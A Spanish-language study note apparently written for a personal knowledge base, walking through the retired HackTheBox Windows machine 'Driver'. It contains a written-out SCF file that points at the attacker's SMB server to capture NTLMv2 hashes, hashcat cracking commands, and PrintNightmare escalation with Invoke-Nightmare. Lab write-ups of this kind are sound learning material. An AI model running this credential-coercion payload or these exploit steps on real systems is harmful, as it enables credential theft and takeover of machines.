---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Driver"
formato: máquina
leido: 
aliases:
  - HTB Driver
  - Driver
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-driver

## De qué va

Máquina **Driver** de HackTheBox (Windows, Fácil, retirada). Cadena **web → SYSTEM**: un panel de "firmware update" con **default creds** deja subir un archivo a un share; planto un **SCF** que fuerza autenticación SMB, capturo el **NTLMv2** de la cuenta de servicio, lo crackeo y el privesc es **PrintNightmare (CVE-2021-1675)**.

## Cadena en una línea

`nmap` (IIS 80, SMB 445, WinRM 5985) → panel *MFP Firmware Update Center* con **`admin:admin`** → sube firmware a un share SMB → planto `@hash.scf` apuntando `IconFile` a mi `impacket-smbserver` → capturo **NTLMv2 de `tony`** → `hashcat -m 5600` (`liltony`) → **WinRM** → winPEAS ve el Print Spooler → **PrintNightmare (CVE-2021-1675)** con `Invoke-Nightmare` crea un admin local → WinRM como ese usuario → `root.txt`.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[Escaneo - identificación de servicio y versión]]
>
> 1. `nmap -p- -sS` + `-sCV` → 80 (**IIS 10.0 / PHP 7.3.25**, auth básica *MFP Firmware Update Center*), 135, **445 (SMB, firmado deshabilitado)**, **5985 (WinRM)**.

^recon

## Foothold — default creds + SCF → NTLMv2 → WinRM

> **Técnica:** [[MOC - AD envenenamiento y relay]] (coerción de autenticación) · [[Cracking offline - matriz de referencia]] · [[WinRM - matriz de referencia]]
>
> 1. El panel abre con **`admin:admin`**. Su única función es subir firmware a un recurso SMB.
> 2. Subo un **SCF** (`@hash.scf`) cuyo `IconFile` apunta a `\\10.10.14.x\share\x.ico`. Cuando un usuario abre la carpeta del share, Windows intenta cargar el ícono → autentica contra mi SMB. El `@` lo ordena primero en la carpeta.
>    ```ini
>    [Shell]
>    Command=2
>    IconFile=\\10.10.14.x\share\test.ico
>    [Taskbar]
>    Command=ToggleDesktop
>    ```
> 3. `sudo impacket-smbserver -smb2support share $(pwd)` captura el **NTLMv2** de `tony` (no hace falta Responder: la coerción ya me trae el hash directo a mi servidor SMB).
> 4. `hashcat -a 0 -m 5600 tony.hash rockyou.txt` → `liltony`.
> 5. **Confirma:** `evil-winrm -i <IP> -u tony -p liltony`; `user.txt`.

^foothold

## Root — PrintNightmare (CVE-2021-1675)

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[CVE-2021-1675 - PrintNightmare]]
>
> 1. winPEAS destaca el servicio **Print Spooler** (`spoolsv`) activo → **PrintNightmare**.
> 2. Subo `CVE-2021-1675.ps1`, bajo la execution policy a `Unrestricted` para el scope actual, lo importo y corro `Invoke-Nightmare -NewUser "v" -NewPassword "pwned"` → crea un **admin local**.
> 3. **Confirma:** `evil-winrm -i <IP> -u v -p pwned` → leo `C:\Users\Administrator\Desktop\root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Cracking offline - matriz de referencia]] (NetNTLMv2, modo 5600) · [[WinRM - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-driver`)
- [ ] Candidato a zettel: **coerción de autenticación por archivo** (SCF, `.lnk`, `.url`, `desktop.ini`) plantado en un share escribible → NTLM capturable; recurre en `[[@htb-flight]]`. Hoy sólo existe el relay, no la coerción como técnica.
- [ ] Candidato a zettel: **CVE-2021-1675 / PrintNightmare** — LPE/RCE por el Print Spooler cargando un driver desde ruta controlada. Enlace naranja arriba.
- [ ] Candidato a matriz: **enumeración de privesc Windows** (winPEAS/PowerUp) — no existe el equivalente de `[[Enumeración de privesc Linux - matriz de referencia]]`.

## Notas

El patrón clave no es el CVE sino la **coerción por archivo**: subir un SCF a un share donde "alguien mira" convierte un upload inocuo en captura de credenciales. El SMB sin firmar y el Spooler encendido son los dos defaults peligrosos que encadenan todo.
